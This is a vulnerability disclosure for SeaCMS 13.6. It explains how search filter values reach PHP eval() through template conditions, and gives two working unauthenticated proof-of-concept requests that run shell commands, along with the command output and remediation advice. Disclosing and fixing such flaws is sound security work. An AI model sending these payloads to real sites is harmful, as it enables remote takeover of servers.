# SeaCMS 13.6 Search Cascade Template Condition Injection Remote Code Execution

## Submission Fields

- Vendor: SeaCMS
- Product: SeaCMS
- Affected version: 13.6, verified. The same vulnerability pattern may affect older versions using `searchtype=5`, `cascade.html`, and `parseIf()` with PHP `eval()`.
- Component: `search.php`, `templets/default/html/cascade.html`, `include/main.class.php`
- Vulnerability class: Server-Side Template Injection / Code Injection
- CWE: CWE-94
- Suggested CVSS v3.1: 9.8, `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`
- Authentication required: No
- User interaction: None
- Remote attack vector: Yes

## Description

SeaCMS 13.6 processes `search.php?searchtype=5` through the default cascade template. User-controlled cascade filter values such as `area` and `yuyan` are substituted into template `{if:...}` expressions and then evaluated by `parseIf()`, which uses PHP `eval()`.

The parameters are length-limited, but PHP backtick execution and `print` make short reflected command execution possible. The authorized remote validation confirmed command execution as the Apache/PHP user.

## Root Cause

`seacms/search.php:184` loads the cascade template for `searchtype=5`.

`seacms/search.php:329` evaluates the resulting template:

```php
$content=$mainClassObj->parseIf($content);
```

`include/main.class.php::parseIf()` evaluates template conditions with PHP `eval()`.

The default cascade template places search filter values into `{if:...}` expressions, so request data becomes PHP expression syntax.

## Proof of Concept

```http
GET /search.php?searchtype=5&area=print%60id%60 HTTP/1.1
Host: <target>
```

Alternative short proof:

```http
GET /search.php?searchtype=5&yuyan=print%60pwd%60 HTTP/1.1
Host: <target>
```

## Observed Result

The response contained command output:

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

The `pwd` probe returned:

```text
/opt/seacms-audit-13.6
```

## Expected Result

Search filter values must not be evaluated as PHP expressions.

## Remediation

- Remove PHP `eval()` from template condition parsing.
- Treat template conditions as data and implement a safe expression parser with a strict grammar.
- Never substitute request parameters directly into executable template expressions.
- Apply strict allowlists to cascade filter parameters.